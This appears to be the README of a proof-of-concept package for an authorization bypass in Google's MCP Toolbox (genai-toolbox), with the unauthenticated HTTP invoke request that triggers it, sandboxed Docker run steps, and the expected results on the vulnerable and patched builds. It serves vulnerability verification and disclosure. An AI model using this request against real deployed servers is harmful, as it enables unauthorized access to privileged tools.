# vulnz-2570 — genai-toolbox tool authorization bypass (CVE-2026-115487)

An unauthenticated caller can invoke a Google MCP Toolbox (`genai-toolbox`)
tool that is configured with `authRequired`. Tools that override
`Tool.Authorized()` to always return `true` are accepted and advertised with
their auth requirement in the manifest, but the server never enforces it.

* Product: Google MCP Toolbox for Databases (`genai-toolbox` / `mcp-toolbox`)
* Affected: 0.26.0 through 1.14.0 (CVE-2026-115487, CWE-306 / CWE-862)
* Vulnerable build: `v1.14.0` (`6b743efff8bf0541d0ec6b204084a6a7ce492adf`)
* Fixed build: `v1.14.0` + upstream commit
  `00ce6356a539242ebb94729038efe960c7173387` (PR #4254), released in `v1.15.0`
* PoC type: negative/positive HTTP delta against two compiled server builds

## Trigger

A minimal `config.yaml` declares one auth service, one privileged `wait` tool
with `authRequired: [privileged-auth]`, and one control `wait` tool without
`authRequired`. `wait` is used because it is one of the tools whose
`Authorized()` was hardcoded to `true`, and it needs no source, credentials or
network. The harness starts each build and sends:

```
POST /api/tool/privileged_wait/invoke
Content-Type: application/json
{"duration":"0s"}
```

with no `Authorization` header and no `<authservice>_token` header.

## Run

```sh
./verify.sh          # builds the image, runs both builds, writes result.json
```

or manually:

```sh
docker build -t vulnz-2570-poc:local .
docker run --rm --network=none --cap-drop=ALL --security-opt=no-new-privileges \
  vulnz-2570-poc:local
```

## Expected result

| build | request | observed |
|---|---|---|
| v1.14.0 | `GET /api/tool/privileged_wait` | 200, `"authRequired":["privileged-auth"]` |
| v1.14.0 | unauthenticated invoke | **200** `{"result":"\"Wait for 0s completed successfully.\""}` |
| v1.14.0 + fix | unauthenticated invoke | **401** `{"status":"Unauthorized","error":"tool invocation not authorized. Please make sure you specify correct auth headers"}` |
| both | control `public_wait` invoke | 200 |

`verify.sh` exits non-zero unless the vulnerable build returns 200 with a
successful tool result **and** the fixed build returns 401 with the
`tool invocation not authorized` error **and** the control tool works on both.

## Files

| file | purpose |
|---|---|
| `Dockerfile` | builds `toolbox-vuln` (v1.14.0) and `toolbox-fixed` (v1.14.0 + patch) |
| `fix-tool-auth.patch` | upstream fix commit diff (removes `Tool.Authorized`) |
| `config.yaml` | auth service + `authRequired` tool + control tool |
| `run.sh` | in-container harness, prints `MANIFEST`/`INVOKE`/`RESULT` lines |
| `verify.sh` | containerized, deterministic verification → `result.json` |
| `expected/` | captured vulnerable and fixed logs |
| `analysis.md` | root cause, fix, reachability, caveats |

## Safety

No network at run time (`--network=none`), no privileged mode, no host mounts,
no credentials. The build stage only fetches the pinned public source and Go
modules.
